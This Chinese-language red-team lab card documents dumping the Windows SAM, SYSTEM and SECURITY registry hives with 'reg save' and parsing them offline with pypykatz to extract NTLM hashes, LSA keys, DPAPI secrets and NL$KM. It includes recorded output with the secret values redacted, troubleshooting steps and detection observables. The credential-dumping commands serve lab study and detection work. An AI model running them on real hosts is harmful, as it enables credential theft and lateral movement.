# SAM 与 LSA 机密（R-CRD-02）

- 适用系统与版本：Windows 10 Pro for Workstations 10.0.19045.7943（管理员高完整性会话）；pypykatz 0.6.13（Kali WSL2）。
- 前提：管理员会话可 `reg save` 导出 `HKLM\SAM`、`HKLM\SYSTEM`、`HKLM\SECURITY`；导出文件含主机密码哈希与 LSA 密钥，仅限实验室保存，测试后删除。
- 占位符：`<OUT>`、`<SAM_PATH>`、`<SYSTEM_PATH>`、`<SECURITY_PATH>`。
- 证据状态：靶场实测（`work/redteam/lab-20261234/raw/run_w2.txt`、`run_k1.txt`）。

## 导出三个配置单元

```powershell
reg save HKLM\SAM <SAM_PATH> /y
reg save HKLM\SYSTEM <SYSTEM_PATH> /y
reg save HKLM\SECURITY <SECURITY_PATH> /y
```

实测（`run_w2.txt:237-249`）：三条命令均返回 `The operation completed successfully.`；文件大小 `w_sam.hiv` 98304 字节、`w_system.hiv` 30,818,304 字节、`w_security.hiv` 53248 字节，三个文件 SHA-256 各不相同（哈希见 raw，不入库）。非提权会话执行 `reg save` 报 `ERROR: A required privilege is not held by the client.`（批次 10 的 `run2.txt:341-350` 已有记录）。

## 直接读机密路径会失败

```powershell
# 即使管理员高完整性，HKLM\SECURITY 下的 Secrets 也不允许直接读
reg query "HKLM\SECURITY\Policy\Secrets"
```

实测（`run_w2.txt:251-254`）：`ERROR: Access is denied.` —— 正确做法是沿用 `reg save` 导出整棵 LSA hive 再离线解析。

## 离线解析 SAM

```bash
pypykatz registry --sam <SAM_PATH> <SYSTEM_PATH>
```

实测（`run_k1.txt:28-43`）：输出 `CurrentControlSet: ControlSet001`、`Boot Key`（16 字节，已脱敏），以及 6 个本地账户的 NTLM 行：

- `Administrator:500:<LM占位>:<NTLM已脱敏>`
- `Guest:501`、`DefaultAccount:503`、`WDAGUtilityAccount:504`、`CodexSandboxOffline:1001`、`CodexSandboxOnline:1002` —— 其中 Guest、DefaultAccount 的 NTLM 是标准空密码值，其余为禁用/沙箱账户。
- 命令还对未提供的 SECURITY/SOFTWARE hive 给出 `WARNING: ... hive path not supplied!`，不影响 SAM 解析。
- 哈希串只作格式说明，不写入卡片；如做离线破解，应在独立卡中引用 [口令攻击与凭据复用](../../口令攻击与凭据复用/README.md)。

## 离线解析 LSA 机密

```bash
pypykatz registry --security <SECURITY_PATH> <SYSTEM_PATH>
```

实测（`run_k1.txt:44-80`）：`Iteration count: 10240`、`Secrets structure format : VISTA`，输出 `LSA Key`、`NK$LM Key`（`run_k1.txt:53-54`）、两条 `LSA DPAPI secret`（History False/True，各含 machine key 与 user key 十六进制，`run_k1.txt:55-62`）、以及两段 `LSASecret NL$KM` 十六进制（`run_k1.txt:63-78`）。密钥值均不写入卡片。

## 看 LSA 配置基线

```powershell
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa
```

实测（`run_w2.txt:443-486`）：本机 `NoLmHash=1`、`LimitBlankPasswordUse=1`、`restrictanonymoussam=1`、`SecureBoot=1`、`LsaCfgFlagsDefault=0`（未开启 LSA 保护）。`LsaPid=0x5d4`（1492）。

## 失败输出与下一分支

- `reg save` 报权限不足：确认当前进程是提升后的令牌（`run_w2.txt:2-63` 显示 `Mandatory Label\High Mandatory Level`），不是仅在管理员组里的中完整性令牌。
- `pypykatz registry` 只给 SAM 会提示缺 SECURITY/SOFTWARE，属正常警告；缺 SYSTEM 时无法解出 Boot Key，必须同时提供。
- 有域控时还涉及 NTDS.dit，本批无域环境未实测，见 [NTDS目录数据库提取-T1003.003.md](../../NTDS目录数据库提取-T1003.003.md)。

## 对应检测观测

- 对 `HKLM\SAM`/`SYSTEM`/`SECURITY` 的注册表读取和 `reg.exe save` 进程创建（4688），以及大 `.hiv` 文件写入。
- `HKLM\SECURITY` 的 handle 请求被拒会记在 4656/4663（若已开启对象审核）；`AuditBaseObjects` 默认 0（`run_w2.txt:449`）。
- 导出文件常在系统盘临时目录出现，可结合 Sysmon 11 的文件创建事件按扩展名 `.hiv` 检索。

## 相关

- 机制正文：[SAM与LSA机密-T1003.002-004.md](../../SAM与LSA机密-T1003.002-004.md)
- 同一批次：[LSASS转储.md](LSASS转储.md)、[DPAPI与浏览器.md](DPAPI与浏览器.md)
- 检测规则：[Windows审计证据](../../../../检测响应/Windows审计证据/README.md)

## 来源与许可

- `reg.exe`、pypykatz 0.6.13（MIT）；项目自行补写。
- 原始输出在 `work/redteam/lab-20261234/raw/run_w2.txt`、`run_k1.txt`（本地，被 `.gitignore` 忽略）。
